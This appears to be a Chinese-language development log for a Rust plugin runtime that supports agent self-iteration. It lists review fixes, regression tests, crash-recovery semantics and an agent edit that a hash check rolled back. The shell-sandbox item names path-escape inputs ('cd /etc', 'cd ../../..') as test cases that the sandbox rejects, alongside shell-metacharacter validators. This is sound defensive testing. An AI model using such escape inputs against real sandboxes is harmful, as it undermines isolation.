3. **REPL 触发**：`kernel iterate-plugins {"target_plugin_paths":["time"], "instruction":"...", "tests_command":"..."}`。9 个 tool call、5 verification attempts、2 successes 后 agent 自主完成：`list_context_files` → `read_context_files` → `replace_files_exact`（编辑正好一处，`0i64` → `dur.as_secs() as i64`）→ `run_plugin_check` → `rebuild_plugin_workspace` → 三次 `run_plugin_test`（前两次因 manifest-path 错误 fail，第三次 agent 自主纠错切到 `plugins/Cargo.toml`）→ `record_iteration_summary`。
4. **rollback 判定**：`final_verdict = rolled_back, blocked_reason = "plugin unavailable: time, reason=HashMismatch"`。P0-13 硬编码 `entry.sha256` 校验（loader 里当时的 TODO 直接信任，此处已改为实际计算并对比）触发 —— 新 rebuild 的 `.so` 与 `index.json` 里的 sha256 不匹配，安全网正确地拒绝上线；journal 回放把源码恢复到 pre-edit 字节。
5. **验证结论**：agent 端 self-iteration 循环 **功能上完全跑通**（正确定位 + 正确编辑 + 通过测试）；hard-rollback 层 **也如设计工作**（sha256 保护线拒绝 stale index 的 promote）。**遗留 finding**：`refresh_artifact_index` 在 `rebuild_plugin_workspace` 后未刷新 `index.json`，需要 candidate 通道在 promote 前统一 sync 一次；已记入下一次修复批次。

耗时：~1.5 min（含 DeepSeek 8 次交互 + 一次 `cargo build fixtures`）。

### 5.2.20 崩溃恢复集成测试（B 批，2026-07-20）

`crates/cordis-runtime/tests/crash_recovery.rs` 用 6 项集成测试覆盖 P0-6 / P0-7 rollback journal 的跨 boot 恢复语义 —— 这些是"设计上安全，但只被单元测试碰过"的最关键路径：

- **`recovery_restores_edited_file_after_simulated_crash`** — persist_journal → 手动 mutate 文件 → drop rollback（模拟 SIGKILL 未 clear_journal）→ 新 boot 调用 recovery → 验证：文件回到 pre-edit 字节，journal 已清理。
- **`double_boot_after_recovery_is_a_noop`** — recovery 完成后用户合法 edit → 第二次 boot 不再有 journal → recovery 是 no-op → 用户 edit 不被 clobber。
- **`recovery_is_idempotent_when_crash_between_rollback_and_clear`** — P0-7 核心场景。手动构造"rollback 完但 clear_journal 前崩溃"状态（journal 存在 + marker 存在 + 用户已 edit）→ 第二次 boot 见到 marker.id == journal.id → 立即短路，不再 rollback → 用户 edit 保留。
- **`stale_marker_does_not_block_a_new_journal`** — 旧 iteration 的 marker 残留 + 新 iteration 的 journal（不同 generation_id）→ recovery 仍然执行新 journal 的 replay。marker 只保护"同一 journal 不重复应用"，不阻塞其它 iteration。
- **`journal_generation_id_is_stable_across_reload`** — journal 落盘 → load_journal 重建 → re-persist 生成新 generation_id。保证 P0-6 durability + P0-7 identity 双属性。
- **`in_memory_rollback_path_applies_when_no_journal`** — 同进程失败恢复分支：没 on-disk journal 但传入 `PluginEditRollback` 时，应用 in-memory rollback。

**关键设计**：`restore_plugin_iteration_workspace` 拆成 `apply_plugin_iteration_journal`（纯 journal 层）+ 后置的 `rebuild_plugin_workspace`。集成测试只调 journal 层，避免依赖真实 cargo build 环境（fixtures 完整性、network 状态、macOS 平台）。前者标 `#[doc(hidden)] pub` 明示是 test hook。

### 5.2.19 回归测试大规模补齐（U/V/W/Y 批，2026-07-20）

第二轮 review 把之前遗漏的 P0/P1/P2 修复补上单测。原则：**测试跟被测代码在同一 crate**——runtime crate 修的 bug 用 runtime 单测，plugin 内部的行为放到 plugin 自己的 `#[cfg(test)]` 里，避免 runtime 测试知道 plugin 实现细节。

**Runtime 层（`crates/cordis-runtime/src/**`）新增 36 项，从 51 → 87：**

- **context/mod.rs** +2：P1-1 CAS 独占语义（8 线程并发 commit 仅 1 成功）；P1-2 反向锁序双工无死锁。
- **execution/gate.rs** +5：P1-8 `eval_first_success` 在 completion_order 不完整时也能收敛；AllOf / AtLeast 语义、cancel_pending 分支。
- **execution/engine.rs** +3：P1-6 `KeyedPair` arity=1/=3 拒绝、AllOf 单入口接受、`cmp_ready` 排序（P1-4）。
- **kernel/plugin_iteration.rs** +7：journal generation_id 唯一性（P0-6）、`load_journal` round-trip、`clear_journal` 幂等、P2-23 `absorb` dedup 保留 first backup、混合 create+delete 的 rollback 语义。
- **kernel/auto_update.rs** +5：P2-27 find≠1 拒绝（0 / 多重）、P1-18 per-patch 失败回滚已应用部分、verify 失败回滚。
- **kernel/notify.rs** +3：P1-10 register dedup、`unregister` 按 (plugin,node) 单点、`unregister_plugin` 只影响 target。
- **kernel/health.rs** +2：P1-11 `sleep_interruptible` 早退（500ms 内响应停止）、自然完成路径。
- **plugin/package.rs** +2：P1-49 `normalize_crate_name` 冲突（foo-bar / foo_bar / a/b / a-b 归一同名）。
- **plugin/tooling.rs** +2：P1-17 `write_pretty_json` tmp+rename 无 leftover、`stage_then_rename_file` 保留 exec 位。
- **agent.rs** +3：P1-32/33 `compact_history` 阈值下 no-op、阈值上 shrink+重算 estimated_tokens、`estimate_tokens` 长度线性。

**Plugin 层（`fixtures/plugins/**`）新增 30 项：**

- **git/src/lib.rs** +7：P0-18 `is_safe_ref` 拒 leading-dash / shell metachars / 空、`is_safe_hash` 拒 slash、`validate_commit_message` 只拒空（不再子串禁词）、接受含 `--force` 字面的正常 commit message。
- **filesystem/src/lib.rs** +3：P0-19 `canonicalise_for_whitelist` 已存在路径 / 不存在 leaf 走 ancestor / 不可能路径要么返回 None 要么仍是绝对路径。
- **shell/src/lib.rs** +7：P1-42 `split_script_commands` 尊重双/单引号内 `;`、按 `\n` 或 `;` 顶层分、`split_tokens` 用 shell_words 拒未闭合引号 / 处理带空格的引用参数 / 空输入。
- **gacha/src/lib.rs** +5：P1-43 `gacha_status` 节点拒 `reset` / `pull`、`gacha_entry` 节点接受全命令集、未知 node_id 拒、缺 node_id 走 entry 语义。
- **expr/parser/src/core.rs** +3：P1-45 深嵌套括号 / 右递归 `1^1^1...` 触发 `TooDeep`、正常输入通过。
- **expr/evaluator/src/core.rs** +5：P1-47 pow → Inf / NaN 都触发 `NonFinite`、finite 结果通过、`DivisionByZero` 语义不被 NonFinite 吞、P1-46 factorial overflow 冒泡到 EvaluateExpressionError。
- **expr/evaluator/factorial/src/core.rs** +5：P1-46 n>170 拒绝、170! 仍 finite、大 n 快速拒（<50ms）、domain error 语义、`0!=1!=1`。

**测试组织约定**：runtime 层测试放 runtime crate；插件内部行为放插件自己的 `#[cfg(test)] mod tests`；跨插件共享的 SSRF 单测集中在 `fixtures/plugins/_net/` crate；SDK 层的 `AbiFingerprint::current_build` 单测在 SDK crate。

**运行方式**：
```
cargo test --lib                                    # SDK 3 + runtime 87 = 90
cargo test --manifest-path fixtures/plugins/Cargo.toml --lib
                                                    # git+fs+shell+gacha 22 + expr 组合 13 + net 3
cd fixtures/plugins/expr/parser && cargo test --lib # 3 (excluded from plugin workspace)
cd fixtures/plugins/expr/evaluator/factorial && cargo test --lib # 5 (同上)
cd fixtures/plugins/expr/lexer && cargo test --lib  # excluded, external tests only
```

至此测试面从 51 (runtime lib only) 扩展到 **runtime 87 + SDK 3 + net 3 + plugins 30 = 123 单测**。

### 5.2.18 P2 收尾（T 批，2026-07-17 已闭合）

- [x] **P2-11 空 vision 子目录清理** — `fixtures/plugins/vision/vision-ocr/` 和 `vision-describe/` 只包含 docs 存根、无 Cargo.toml/src；已删除。vision plugin 的 `children = []` 保留，不再有"半吊子子插件"的目录。
- [x] **P2-2 抽 `cordis-net` 共享 crate** — 新 `fixtures/plugins/_net/` (rlib, plugin workspace 内 `exclude` 保证 loader 不当它是 plugin)；`web` 和 `vision` 都改成 `cordis_net::{check_url_safety, ip_is_forbidden}`。SSRF 单测 3 项移入 `_net`，两处原地拷贝彻底消除。
- [x] **P2-13 fingerprint 编译时自动填充** — SDK 加 `build.rs` 通过 `cargo:rustc-env` stamp `CORDIS_RUSTC_VERSION` (从 `rustc --version`) 和 `CORDIS_TARGET`；SDK 加 `AbiFingerprint::current_build(crate_hash, api_hash)` 帮手，plugin 只需提供 plugin-specific hash。SDK 新增 1 个 test 验证 stamp 生效。（fixtures 的硬编码指纹当时保留，后续已全量迁移 —— 见下方 P2-13 fixture 迁移条目。）

**至此 review 计划的所有 findings 全部处理完毕。**

**P2-1（Kernel↔Plugin 工具下沉）标为 not-a-finding**：review 时把它当作违反 CLAUDE.md 边界原则的问题。经确认，`read_file` / `write_file` / `search_code` / `run_command` 这类 agent 直接依赖的基础能力**属于 Kernel = 最小可用单位** 的设计定义之内 —— Kernel 不是"零工具的调度框架"，而是"agent 拿起就能跑的最小自包含 runtime"。CLAUDE.md 里 "shell/filesystem/web/git 应作为 plugin" 描述的是**能力扩展方向**，不是要把已有的基础工具全部剥离出 kernel。因此：

- `filesystem` / `shell` / `web` / `git` 插件继续存在，用于**扩展 & 覆写**（比如换 web 搜索源、切换 shell backend）。
- Kernel 里内建的 `agent_read_file` / `write_file` / `search_code` / `run_command` 保留作为**默认实现**，避免"没插件 agent 什么都做不了"的启动死锁。
- 未来若要真做插件覆写，`invoke_plugin("/filesystem/*", ...)` 已经可用；agent 可以选择性调用。

未来 review 无需再把这一条列为 finding。

### 5.2.17 P2 剩余打磨（Q/R/S 批，2026-07-17 已闭合）

**Q 批 (rollback / promote 语义):**

- [x] **P2-22 stage_process_command 对称 canonicalize** — 两侧同时成功才用 canonical 路径，任一侧失败则同时 fallback，`starts_with` 比较像与像，不再 false-positive Invariant。
- [x] **P2-23 absorb dedup** — `PluginEditRollback::absorb` 按 rel_path 去重（保留 first backup），rollback 反向仍到达 pre-edit 状态；journal 大小不再随长 iteration 循环爆炸。
- [x] **P2-24 Blocked 语义说明** — Partial + !manual_approved 保留 candidate 供后续 approve 是 by design；加代码注释说明下次 iterate 会替换 candidate 的 UX hazard。
- [x] **P2-25 promote 失败 rollback** — Pass/Pass 与 Pass/Partial+approved 分支的 `promote_candidate()?` 都换成 match，Err 时显式 rollback candidate + restore workspace，把 promote error 挂到 blocked_reason 后返回。之前 promote fail 让工作树 + journal 双残留。
- [x] **P2-26 expect_substring 严格化** — 新增 `exact:` 与 `line:` 前缀，让 verifier plugin 输出可用精确匹配；无前缀保持 legacy contains 行为。

**R 批 (tooling):**

- [x] **P2-19 cleanup_fixture_lockfiles 加 opt-in** — 只在 `CORDIS_CLEAN_FIXTURE_LOCKFILES=1` 时才删；避免每次 build 后误删并发读者持有的 Cargo.lock，也不再影响可重现构建。
- [x] **P2-28 modtime 失败取 now**（非 UNIX_EPOCH）— dirty-tracking 不再把无法读 mtime 的文件误判为"极老"；log stderr 提示。
- [x] **P2-29 rebuild_plugin_workspace 加 strip_proxy_envs** — 与 `run_command` 对齐；企业代理下不再挂起。
- [x] **P2-30 rebuild 加 build timeout** — 新 helper `run_command_with_timeout` (20min 默认，`CORDIS_BUILD_TIMEOUT_SECS` 覆盖) + poll-based kill+wait；死循环 build.rs 不再挂死 iteration 管道。
- [x] **PR3-P1 tooling 子进程管道并发排空** — `run_command_with_timeout` spawn 后立即把 stdout/stderr 各交给 reader 线程 drain（同 `std::Command::output` 内部做法），轮询循环不变；此前管道要等循环退出才读，>64KiB 输出会阻塞子进程 write，健康构建被 deadline 误杀。kill 失败（注入可测）时记录并跳过 wait，避免无限等待。
- [x] **PR3-P3 prepare 路径全量超时** — `prepare_artifacts` 链路的 `cargo metadata`（`load_workspace_metadata` / `built_dylib_path`）与 `cargo build`（`build_plugin_artifact` / `build_dirty_dylib_plugins`）全部切换到带超时执行器 `run_command_timed`（复用 `run_command_with_timeout` + `CORDIS_BUILD_TIMEOUT_SECS`，非零退出的错误文本与原 `run_command` 逐字节一致）；原未超时的 `run_command` 已无生产调用点，移除以防"无超时旁路"重新引入。
- [x] **PR3-P2 verifier 命令管道并发排空 + 进程组击杀** — `run_shell_command` spawn 后立即并发 drain 两条管道（防大输出被误杀）；Unix 上 spawn 前 `process_group(0)`，超时时 `kill(-pid, SIGKILL)` 连孙进程一起杀防孤儿；进程组已消失（ESRCH）时记录并跳过 wait。`poll_until_exit` 注入式测试结构不变。
- [x] **PR3-P6 输入收集不跟随符号链接 / 防环** — `collect_dir_entry` 改用 `entry.file_type()`（lstat，不跟随）判目录并跳过全部符号链接：crate 内目录链接指向外部时不再把无关文件纳入 `input_probe`/指纹（新增越界回归测试），指向祖先的链接不再无界递归（旧行为 ENAMETOOLONG）；真实目录经共享 `visited` 集合保证至多进入一次。
- [x] **P2-12 QQ 硬编码路径**（部分修）— 新 `runtime_config_path()` 从 `$CORDIS_FIXTURES_ROOT` 派生；env 未设置时回退到历史 `/root/CordisClaw/...`。
- [x] **serve 加 `--no-startup-invoke`（本地测试劫持线上流量修复，2026-07-22）** — serve 启动段原先无条件执行 `startup_invoke.json`（起 qq HTTP 8099 + 连真实飞书 WSS）；本地落地测试实例与线上 bot 共用渠道凭证，测试期间飞书把用户消息推给测试实例，实例发出"思考中"两段式占位卡片后被测试脚本 exit 杀掉，内存 `PENDING_CARDS` 丢失，用户侧卡片永久停留（已实际发生）。新增 `--no-startup-invoke` flag + `CORDIS_NO_STARTUP_INVOKE` 环境变量：跳过启动段全部自动 invoke 并打印明确日志，插件加载 / invoke / execute / REPL 不受影响。`parse_root_and_runtime_only` 重构为 `parse_serve_args`（env 读取在外壳，内层纯函数可测），main.rs 补 4 个参数解析单测。约定：本地落地测试一律带该开关。
- [x] **P2-13 fingerprint per-build**（fixture 迁移完成）— 21 个 fixture 插件的 `abi_fingerprint_value()` 全部从硬编码 `AbiFingerprint { rustc_version: "1.85.1", target_triple: "x86_64-unknown-linux-gnu", ... }` 迁移到 `AbiFingerprint::current_build(crate_hash, api_hash)`；Cargo.toml 的 `[package.metadata.cordis.abi_fingerprint]` 删除 rustc_version/target_triple 两行（SDK 的 `AbiFingerprint` 加 serde default，缺省时填当前工具链值，显式声明仍生效）；host.rs 两处插件脚手架模板与 agent.rs 的插件创建 prompt 同步。修复动机：硬编码 linux triple 导致 macOS 等非 linux-x86 宿主上所有 dylib 插件被 target_triple 预检拒载（`Unavailable(AbiMismatch)`），serve 无法冷启动。SDK 补 serde-default 单测；macOS (aarch64-apple-darwin) 实机 serve + invoke 验证通过。

- [x] **R6 ArtifactBuildLock 陈旧锁回收 + Drop 归属判定**（2026-08-09）— 两处构建锁缺陷：(a) `maybe_remove_stale_lock_with_fs` 原判据 `!lock_pid_is_live(pid) || age > 300s` 是 OR 条件——持有者进程仍存活、只是构建超过 5 分钟（默认构建超时 20min）锁就被后来者 unlink 接管；(b) `ArtifactBuildLock` 的 `Drop` 无条件 `remove_file`——A 的锁被 B 夺走后 A 结束时的 Drop 会把 B 的锁文件删掉。修复：可解析 JSON 锁只按 `!lock_pid_is_live(state.pid)` 回收，去掉 age 闸门（`STALE_LOCK_TIMEOUT` 常量删除；300s 语义注释改写为 pid 复用风险的取舍——死进程 pid 被 OS 复用到无关进程时陈旧锁会保留到该 pid 死亡，属有意的安全优先取舍；legacy / 无法解析文件仍走 mtime 路径 `LEGACY_STALE_LOCK_TIMEOUT` 不动）；`ArtifactBuildLock` 增加 `pid: u32` 字段（acquire 成功时记录 `process::id()`），`Drop` 改为读回锁文件解析 `ArtifactBuildLockState`，仅当 `parsed.pid == self.pid`（或文件已不存在）才删除，文件已是他人 pid → 不删（锁已被接管），读失败 / 解析失败 → 保守不删 + eprintln 诊断（避免误删他人锁；残留文件可由 legacy mtime 路径兜底回收）。测试：新增 5 个单测（live pid + 超龄 JSON 锁必须保留 / Drop 时他人 pid 不删 / Drop 时不可解析不删 / Drop 时文件已缺失 no-op / Drop 时文件不可读 EISDIR 不删）。
- [x] **R7 rebuild_plugin_workspace 补 ArtifactBuildLock**（2026-08-09）— agent 工具入口（host.rs 直调）此前完全绕过 `prepare_artifacts` 的构建锁：stage dylib 后对 index.json 做 load-修改-整文件写回，与并发 prepare_artifacts 互踩 artifacts 与 index.json（读-改-写丢对方更新，full_rebuild 时 artifacts 目录还会被 remove_dir_all）。修复：命名插件路径在入口处（"/" 委托检查之后）获取同一个 `ArtifactBuildLock`（与 prepare_artifacts 共用 fixtures root 下的 `.artifacts-build.lock`），作用域持有到函数结束，超时按 `ArtifactBuildLockTimeout` 传播。"/" 全量路径委托 `rebuild_fixture_artifacts` → `prepare_artifacts`（内部已取锁），此处若再取锁会自死锁（同进程同 pid 锁重入），调用图确认 prepare_artifacts 不会回调 rebuild_plugin_workspace。测试：新增 2 个集成测试（rebuild 期间锁文件存在且记录本进程 pid（线程 + 轮询断言，锁持有到返回后文件消失）/ 预先埋入 dead-pid 陈旧锁时 rebuild 会回收并最终释放），既有全部 rebuild / prepare 集成测试照常通过。
- [x] **R1 agent_send 摘除-重插窗口**（2026-08-09）— `agent_send` 把 session 从 `agent_sessions` remove 出来、锁外跑 `respond`（可能很长）、最后无条件插回，存在三个缺陷：(a) respond panic 时插回永不执行，会话永久丢失；(b) respond 期间 `drop_session` 只删到快照，结束后会话被复活且 auto_save 重写快照；(c) 并发第二个 agent_send 误报 `AgentSessionNotFound`，消息静默丢失。修复：`RuntimeHost` 新增 `inflight_sessions` / `dropped_during_turn` 两个 `BTreeSet`（struct 字段 + boot 初始化同步）；`agent_send` 摘除与 inflight 标记在 `inflight → agent_sessions` 锁序下原子完成（无"已 remove 未标记"窗口），respond 用 `catch_unwind(AssertUnwindSafe(..))` 包裹，panic 也走收尾（会话不丢失，返回 `Invariant` 错误）；收尾在 inflight 锁下原子完成"检查 dropped → auto_save → 插回 → 摘除标记"，与 `drop_session` 的标记互斥，杜绝复活竞态；`drop_session` 对 in-flight 会话标记 `dropped_during_turn` 而非只删快照；`agent_start_with` 对新会话做防御性 `mark_dropped_if_inflight`（当前 id 由 `normalize_request_id` 生成不会撞车）。`core/error.rs` 新增 `AgentSessionBusy { session_id }`（文本风格与 `AgentSessionNotFound` 一致）。测试：单测 4 个（respond panic 后会话仍在且可继续使用 / panic 错误文本三载荷逐字节 / mark_dropped_if_inflight 双臂 / AgentSessionBusy 变体文本）＋ 集成 2 个（阻塞 mock server 控制时序：respond 期间 drop_session → turn 结束不复活不重写快照；并发第二个 send 得 `AgentSessionBusy` 而非 `NotFound`）。
- [x] **R2 cleanup_retired_snapshots 驱逐删除被 pin 的快照目录**（2026-08-09）— 上限驱逐循环对最旧条目无条件 `remove_dir_all`，无视 Weak 仍被 in-flight session 的强 Arc pin 住——被 pin 快照上的 Process 插件后续 invoke 全部 spawn failed。修复：上限驱逐提取为具名函数 `evict_retired_snapshots`（retain 之后才死的竞态窗口内才删目录），`upgrade().is_some()` 的活条目立即停止、保留积压并记诊断日志（`[snapshot-retire] ... pinned by live sessions; keeping backlog`），只删已死条目。测试：更新原 live-cap 测试为新语义（70 条全 pin 保留、目录全存活），新增 2 个（70 pinned + 10 dead 混合：dead 照删 pinned 全保留 / 纯函数"删死条目"臂直测（retain 后竞态窗口））。
- [x] **R3 promote/rollback/approve 不校验 candidate 身份**（2026-08-09）— `iterate_plugins` Step 4 `reload_candidate` 暂存候选、Step 7 finalize 直接 take 当下条目，不校验 snapshot_id 是否等于本迭代暂存的那份；`reload_candidate` 是公开 API 且内核定时器自动迭代可触发，两步之间候选可被替换，导致 promote/rollback 一份从未验证的快照。修复：`promote_candidate` / `rollback_candidate` 拆出 `*_matching(expected: Option<&str>)` 内部变体（公开 API 不变，REPL/手动路径传 `None` 不校验）；`finalize_plugin_iteration` 把 Step 4 记录的 `state.candidate.candidate_snapshot_id` 传给 promote/rollback（`rollback_candidate_if_staged` 同步加 expected 参数）；promote 的身份校验在 take 同一把锁内原子完成，rollback 在 restore 之前完成，不一致返回 `Invariant`（`candidate_replaced_error`，文本 "candidate snapshot replaced during plugin iteration: expected X, got Y"）且不取走候选；`approve_blocked_iteration` 用 blocked 结果里记录的 candidate 校验后 promote，不一致时保留 blocked 条目并报错。测试：单测 4 个（promote 拒绝替换候选且候选仍 staged / rollback 同样拒绝 / finalize Pass-Pass 路径拒绝 / 错误文本逐字节）＋ 集成 1 个（Blocked 后公开 API reload 替换候选 → approve 拒绝、blocked 条目保留）。
- [x] **R8 snapshot GC 的 staging 锁在 remove_dir_all 前已释放**（2026-08-09）— `try_acquire_for_gc` open→flock(EX|NB)→`inspect` 立即解锁返回 true，调用方随后 `dir_size_bytes` + `remove_dir_all`；锁只当探针用，试锁→解锁→删除之间并发 boot 仍可插进 staging 窗口。修复：`try_acquire_for_gc` 改为返回持有锁的 `Option<Guard>`（复用既有 `snapshot_staging_lock::Guard`，flock 持有到 Guard drop），GC 调用方持锁跨越 `dir_size_bytes` 与 `remove_dir_all` 全程，删除完成后 drop 释放；同进程 boot 的 `hold` 非阻塞试锁失败本就退化为 mtime-only 行为，不会死锁。测试：更新既有 `try_acquire_for_gc` 断言为 `is_none()/is_some()`，新增 1 个（GC Guard 持锁期间用锁文件路径直接 `flock(EX|NB)` 断言并发取锁失败，Guard drop 后同一 fd 可取）。
- [x] **R9 blocked_iterations 无上限**（2026-08-09）— Blocked/InfrastructureFailure 一律 `blocked.insert(iteration_id, 完整结果)`，仅靠 approve 或后续同 id 结局摘除；iteration_id 每次迭代唯一，反复 Blocked 无界增长。修复：插入后若超 64 条（`MAX_BLOCKED_ITERATIONS`，与 plugin_history / invocation_samples 上限一致）则 `pop_first()` 淘汰最旧条目（BTreeMap 按 key 有序，iteration_id 由 `normalize_request_id` 生成、前缀带毫秒时间戳）。测试：新增 1 个（插入 65 条唯一 id 的 Blocked → map 长度 64、最旧被淘汰、最新保留）。

**S 批 (fixture / naming / misc):**

- [x] **P2-3 / P2-4 tool spec 命名冲突注释** — `run_plugin_check` / `run_plugin_test` / `rebuild_plugin_workspace` 在 RuntimeShell 和 PluginIteration 两个 backend 里同名不同 schema；加注释说明未来若统一 dispatch table 需要重命名。
- [x] **P2-5 `#[repr(C)]` on String 结构体注释澄清** — 说明 outer layout stable、String 内部不稳定，跨 toolchain 只靠 `AbiFingerprint::rustc_version` 校验；真正 FFI 需要 `*mut c_char`。
- [x] **P2-10 `fixtures/plugins/root/Cargo.toml` children 清空** — `./child` 已删；`children = []` 让 `PackageResolver` 不再报缺失依赖。

**Kernel↔Plugin 边界 — 设计说明（非 finding）:**

- `filesystem` / `shell` / `web` / `git` 插件：**扩展与覆写点**，让用户可以替换 web 搜索源、shell backend 等。
- Kernel 内建 `agent_read_file` / `write_file` / `search_code` / `run_command`：**默认实现**，保证"最小可用 runtime"—— 没插件时 agent 也能干活。
- 这里的 Kernel 定义是"agent 拿起就能跑的最小自包含系统"，不是"零工具的纯调度框架"。CLAUDE.md 中"shell/filesystem/web/git 应作为 plugin"应理解为**能力扩展方向**，而非要求从 kernel 剥离已有基础工具。

**未做（大改动，非紧急）:**

- **P2-9 / P2-11 Task/Gate/Terminal fixture + `vision-ocr` / `vision-describe` 空目录** — P2-11 已在 T 批处理；P2-9 属于 test coverage 提升，需要真实场景 fixture。

### 5.2.16 P2 文档同步（P 批，2026-07-17 已闭合）

- [x] **`rs-files-responsibility.md` 重写**（P2-14）— execution/kernel/agent/service 表全部更新为当前代码状态。删除 `actor.rs`、`run_deterministic` 死代码条目；加 `notify.rs`、`health.rs`、`html_render.rs`；标注每个模块里已应用的 P0/P1 修复号。
- [x] **`runtime-semantics.md` self-iteration 章节**（P2-16）— 2.3 Actor 段去掉；3.1 `RuntimeHost` API 明确 `iterate_plugins()` 是主入口，`run_iteration()` 是 legacy；3.3 AutoUpdater 标 legacy 并列出 P1-18 / P2-27 修复。
- [x] **`design-blueprint.md` 行号 / 工具数**（P2-17）— "16 个内核工具" 更新为"约 20 个"并标注 P2-1（file/shell 类工具下沉计划）；`host.rs:2045` 换为函数名引用（源码行号随时变化）。
- [ ] **P2-1 Kernel↔Plugin 边界收敛（工具下沉）** — Kernel 侧 file/shell/search 工具仍在 `agent.rs`，未真正下沉到 `filesystem`/`shell`/`web`/`git` 插件（agent 端提示词也未改）。属于产品级重构，不在本轮 review 范围。
- [ ] **P2-2 SSRF util 抽 `cordis-plugin-net`** — web / vision 依然复制粘贴同一份 `ip_is_forbidden`；抽 crate 需要 workspace 布局调整，留到后续。
- [ ] **P2-15 status-and-open-items 日期与内容落后** — 已随本轮更新；本文件即"最新状态"。

### 5.2.15 P2 代码打磨（O 批，2026-07-17 已闭合）

- [x] **`make_execution_id` unique**（P2-18）— 加进程本地 `AtomicU64` seq；纳秒 + seq 组合，时钟回拨或同纳秒 boot 不再撞 id。
- [x] **`plugin/invoke.rs` NUL/JSON 严格化**（P2-20/21）— `CString::new(node_id)` 失败明确报错；`payload` 反序列失败也不再吞成 null。
- [x] **`net.rs::ArcSpec.required` 注释更新**（P2-6）— 说明 required 已由 `is_transition_ready` 强制。
- [x] **`scheduler.rs::run_deterministic` 死代码删除**（P2-7）— 连同 `ScheduledNode` / `ExecutionReport` / `ReadyItem` / 私有 `cmp_ready` 一并删除；保留 `SchedulerConfig`（`ExecutionConfig` 依赖它）。
- [x] **`auto_update.rs` text patch 严格化**（P2-27）— `find` 命中数 !=1 直接报错（0 → 未找到；>1 → 需上下文），不再 `replacen(1)` 静默取首个。
- [x] **`respond` err path 补 Assistant placeholder**（P2-31）— 分离 `respond` / `respond_inner`；Err 时若 `transcript` 里有 orphan User，插入 `[error] <msg>` Assistant 条目，retry 同 session 不再 double-record 用户输入。
- [x] **`from_snapshot` api_key 澄清**（P2-33）— 加注释说明 `#[serde(skip_serializing)]` 让 api_key 恢复时为 `None`，`resolve_api_key` 从 env 补，避免"雷带毒配置"担忧。
- [x] **`AGENT_INJECT_QUEUE` 已知局限文档化**（P2-32）— 加注释说明单 static + 多 session 的 mis-routing 风险为 latent（当前只跑一个 primary session），per-session queue 是未来工作。
- [x] **`loader::read_plugin_docs` 显式记诊断**（P2-34）— `if let Ok` 换成 `match`，Err 分支写 stderr；架构不兼容/missing symbol 的 dylib drift 不再静默。**2026-07-22 根因闭合**：Err 分支不再 fall back 到 cached docs + `insert_loaded`，改为 `insert_unavailable(SymbolMissing)` + required 传播——dlopen 失败的 dylib 从此在 load 时就标 Unavailable，不再等到首次 invoke 才暴露。
- [x] **QQ `unwrap()` 换 `unwrap_or_default`**（P2-35）— `/health` 响应 JSON 编码失败不再让整个事件循环 panic。
- [x] **Gacha state path**（P2-38）— 优先用 `$CORDIS_FIXTURES_ROOT/../data/gacha/state.json`，摆脱 cwd 依赖。
- [x] **Gacha avg 5★ 公式**（P2-39）— 新增 `char_5_star_count` 字段并用于 avg 计算；旧公式 `total_pulls / pity_5_total` 实际 ≈ 1，一直是错的。
- [x] **Shell `ShellPlugin::fixtures_root` 注释**（P2-36）— 说明当前始终 None，保留字段作为未来 host-injected default 的扩展点。
- [x] **Shell `run_repl` isatty 检查**（P2-37）— 非 TTY 立即返回错误，headless host 不再 hang。

### 5.2.14 P1-25 收尾（2026-07-17 已闭合）

- [x] **Session self-lookup 冲突**（P1-25）— 新增 `PendingSessionAction` 与 `RuntimeHost::pending_session_actions` 侧信道；`agent_compact_context` 先尝试 `get_mut(session_id)`，命中就立刻应用（例如从别的 session 调过来的），未命中则 `queue_session_action(session_id, CompactHistory)` 并返回 `{"deferred": true, ...}`。`agent_send` 在 respond 完成后 reinsert 前 drain 队列并应用；单一活跃 session 的 self-lookup 不再 `AgentSessionNotFound`。之前评估需要 `Arc<Mutex<Session>>` 大重构；这个方案只加了一个 side-channel Mutex，兼容现有 remove/insert 模式，代价是 compact 在 turn 结束时执行而非中途。

### 5.2.13 P1 收尾（L/M/N 批，2026-07-17 已闭合）

**L 批 — Agent 深修 (P1-31, 34, 36, 37):**

- [x] **96-turn overflow 保留 partial history**（P1-31）— err path 前把 `messages` 里超出 `self.history` 的部分抄回 `history` 并累加 `estimated_tokens`；retry 同 session 不再从零 replan。
- [x] **Streaming reader 生命周期文档化**（P1-34）— 加显式注释说明 reader thread 通过 `reqwest::Client::timeout` bound 停止；未做零成本 abort（需要底层 TCP-level cancel）。
- [x] **`execute_agent_tool_call` unknown-tool 防双计**（P1-36）— 增加 `debug_assert!` 保证外层 filter 起作用；不再自增 `unknown_tool_strikes`（respond 已加过一次）。
- [x] **Timeout 联动**（P1-37）— `respond` 里的 turn budget 用 `max(timeout_ms, stream_timeout_secs * 5s)`，两套配置合并为 effective_budget_ms。

**M 批 — Shell / Gacha / package.rs (P1-41, 42, 44, 48, 49):**

- [x] **Shell cwd escape**（P1-41）— `BuiltinShell` 加 `sandbox_root: PathBuf`，`cd` canonicalize 后必须 `starts_with(sandbox_root)`；`cd /etc` / `cd ../../..` 被拒。
- [x] **Shell 引号 + 未闭合报错**（P1-42）— `split_script_commands` 重写按引号感知切分 `;`/`\n`；`split_tokens` 换用 `shell_words::split` 并对未闭合引号返回 Err，caller 显式处理。
- [x] **Gacha 并发保护 + 反序列化不 clobber**（P1-44）— 新增 `STATE_LOCK: Mutex<()>` 包住 read-modify-write；load 失败不 default-reset，改设 `SAVE_BLOCKED` 阻止后续写；save 走 tmp + rename。
- [x] **`generated_agent_docs_allowed` 需显式 opt-in**（P1-48）— `CordisMetadata::allow_generated_docs` 默认 `false`；只 `crate-type=["dylib"]` 不再自动豁免 docs 契约。
- [x] **`normalize_crate_name` 冲突检测**（P1-49）— `PackageResolver::resolve` 收尾扫所有 plugin 路径的规范化 crate name，出现冲突立即 `RuntimeError::Invariant` 报告冲突组，不再等 cargo 阶段拿到晦涩错误。

**N 批 — main.rs + graph (P1-51, 52, 53):**

- [x] **Graph cycle 与真根区分**（P1-51）— cycle 参与节点 topo_level = `usize::MAX` 而非 `0`；HTML render / execution ordering 现在可以按 level 排序时把 cycle 排最后。
- [x] **main.rs sessions LRU eviction**（P1-52）— `MAX_SESSIONS = 512` 硬上限；超出时淘汰最早 group 并 `delete_session_snapshot` 清理磁盘。
- [x] **main.rs message misrouting**（P1-53）— 移除 group 循环里 `while let Ok(late) = rx.try_recv() { inject_queue.push_back(late) }`——那段代码把任意 group 消息灌到当前 group 的 inject 队列。由外层 `loop { rx.recv() }` 保证按 group 分片。

